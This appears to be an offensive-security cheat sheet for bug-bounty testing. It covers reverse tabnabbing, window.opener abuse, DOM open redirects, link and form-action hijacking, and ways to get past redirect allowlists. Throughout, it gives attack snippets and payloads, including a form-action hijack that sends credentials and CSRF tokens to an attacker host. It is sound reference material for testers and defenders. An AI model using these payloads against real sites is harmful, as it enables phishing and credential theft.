# Tabnabbing & Navigation Abuse

Client-side navigation bugs: the attacker influences **where the browser goes** or
**what a trusted link/opener does**, without running script. Covers reverse
tabnabbing, `window.opener` abuse, client-side (DOM) open redirect, link/form
manipulation, and the `noopener`/`noreferrer` gaps that enable them.

Legend: `‹…›` · `▸` · `⚑` · `★`. Full server-side/parser redirect taxonomy lives
in `../open-redirect`; this file is the **client-side + tabnabbing** half.

---

## 1. Reverse tabnabbing ★

When the victim opens an attacker-controlled page via `target="_blank"` (or
`window.open`) **without `rel="noopener"`**, the opened page gets a live
`window.opener` handle and can **repoint the original (trusted) tab** to a
phishing clone. The victim finishes on the attacker's site, switches back to the
tab they trust, and finds a convincing "please re-login" page.

```html
<!-- vulnerable link on the trusted site -->
<a href="https://attacker.example/post" target="_blank">Read more</a>
```
```js
// on attacker.example/post:
if (window.opener) window.opener.location = 'https://trusted-example.evil/login';
```
[OWASP Reverse Tabnabbing](https://owasp.org/www-community/attacks/Reverse_Tabnabbing) ·
[OWASP WSTG 4.11.14](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/14-Testing_for_Reverse_Tabnabbing).

⚑ **Major browser change (2021–2023):** Chrome/Firefox/Safari now imply
`rel=noopener` for `target="_blank"`, so the plain HTML-anchor case is **largely
dead in current browsers**. It remains valid when:
- the link is opened via **`window.open()` without `'noopener'`** (JS popups do
  *not* get the implicit protection),
- the page targets/old browsers still in the program's supported matrix,
- the site **explicitly re-enables** opener (sets `rel` without `noopener`, or
  manipulates the window).

Honest severity: **low→medium**, phishing-grade, needs a user click. Report it as
a best-practice/defense-in-depth issue unless you can show a realistic exploit on
an in-scope browser.

---

## 2. `window.opener` abuse (beyond location)

A live `opener` also exposes (same-origin only) the opener's DOM, and cross-origin
a small API surface (`opener.location` is settable, `opener.postMessage`,
`opener.close()`).
```js
window.opener.location = '//‹host›/phish';   // cross-origin: allowed (navigation)
window.opener.postMessage('…','*');           // if opener listens (→ 06 D11)
```
⚑ Same-origin popups give full DOM access to the opener — if the attacker page is
*same-origin* (e.g. an open redirect sent the victim to attacker content on the
trusted origin), `opener` becomes a full read/write primitive.

---

## 3. `noopener` / `noreferrer` gap audit

- `rel="noopener"` → severs `window.opener` (the fix).
- `rel="noreferrer"` → also severs opener **and** strips `Referer`; but some older
  engines treated them independently — `noreferrer` alone was not always enough.
- `rel="nofollow"` → **does nothing** for tabnabbing (SEO only).

Audit pattern: find every `target="_blank"` and every `window.open(` and check the
`rel`/features. Dynamically built `rel` strings that drop `noopener` on some code
paths are the real finding on modern targets.
```html
<a target=_blank rel="nofollow">        <!-- VULN pattern (no noopener), pre-implicit-noopener browsers -->
<script>window.open(userUrl)</script>    <!-- VULN: no 'noopener' in features -->
```

---

## 4. Client-side (DOM) open redirect ★

Client JS reads an attacker source (`location.hash`, a query param,
`document.referrer`, `postMessage`, `window.name`) and assigns it to a navigation
sink. No server `Location` header involved.

**Sources → sinks:**
```js
// sinks that navigate:
location = v; location.href = v; location.assign(v); location.replace(v);
window.open(v); window.location = v;
// typical vuln:
location = new URLSearchParams(location.search).get('next');
location.href = decodeURIComponent(location.hash.slice(1));
```
**Payloads** (defeat naive validation — full set in `../open-redirect`):
```
?next=//‹host›/phish
?next=https:/‹host›
?next=/\‹host›
#//‹host›
?next=https://trusted.example@‹host›
?next=https://trusted.example%2F%2F‹host›       (depends on parser)
```
⚑ If the sink accepts `javascript:`, it is **DOM XSS**, not redirect → `../xss`
(C6). `.replace()` leaves no history entry (stealthier for phishing).

Impact: standalone **low→medium**; the value is the **chain** — OAuth/OIDC
`redirect_uri` token theft, SAML relay, leaking a one-time code in the URL,
bouncing a victim to a credential-phish in a way that looks like the trusted site
initiated it. See `07` and `../oauth-saml`.

---

## 5. Link manipulation (`a.href` / `form.action` hijack)

The page writes an attacker source into an existing link or form target, so a
trusted-looking control now points at the attacker.
```js
// link:
document.querySelector('a.download').href = params.get('url');   // ?url=//‹host›/evil.exe
// form:
loginForm.action = params.get('return');                         // ?return=//‹host›/collect
```
▸ **Href hijack** → victim clicks the site's own "Download"/"Continue" and goes to
you (malware delivery, phishing).
▸ **Action hijack** → the victim's credentials + any CSRF token submit to your
host (credential theft that *defeats* CSRF tokens — the token travels with the
hijacked submit). ⚑ This is a strong finding: call out the token exfiltration.
[PortSwigger: DOM-based link manipulation].

---

## 6. `window.name` as a navigation channel

`window.name` persists across navigations (even cross-origin). An attacker page
sets it, then sends the victim to the trusted page whose JS reads `window.name`
into a nav/redirect sink.
```js
// attacker page:
name = '//‹host›/phish'; location = 'https://trusted.example/consumer';
// trusted consumer: location = window.name   → redirect you control, no param in URL
```
⚑ Stealthy (nothing in the URL). Also a general data channel (`06` D9).

---

## Bypass / evasion (navigation family)

- **Allowlist `startsWith('/')`** → `//host`, `/\host`, `/%09/host`,
  backslash/userinfo tricks (`../open-redirect`).
- **Allowlist "must contain trusted.example"** → `https://trusted.example.‹host›`,
  `https://‹host›/?x=trusted.example`, `https://trusted.example@‹host›`.
- **`javascript:` blocked but redirect allowed** → still a redirect finding; or try
  `data:`/`vbscript:` legacy (mostly dead) for XSS escalation (`../xss`).
- **Implicit-noopener browsers kill tabnabbing** → pivot to the `window.open()`
  path or report defense-in-depth; combine redirect + phishing (§4) instead.
- **`noreferrer` present but `noopener` absent on old engines** → still exploitable
  on those builds; scope it to the program's browser matrix.
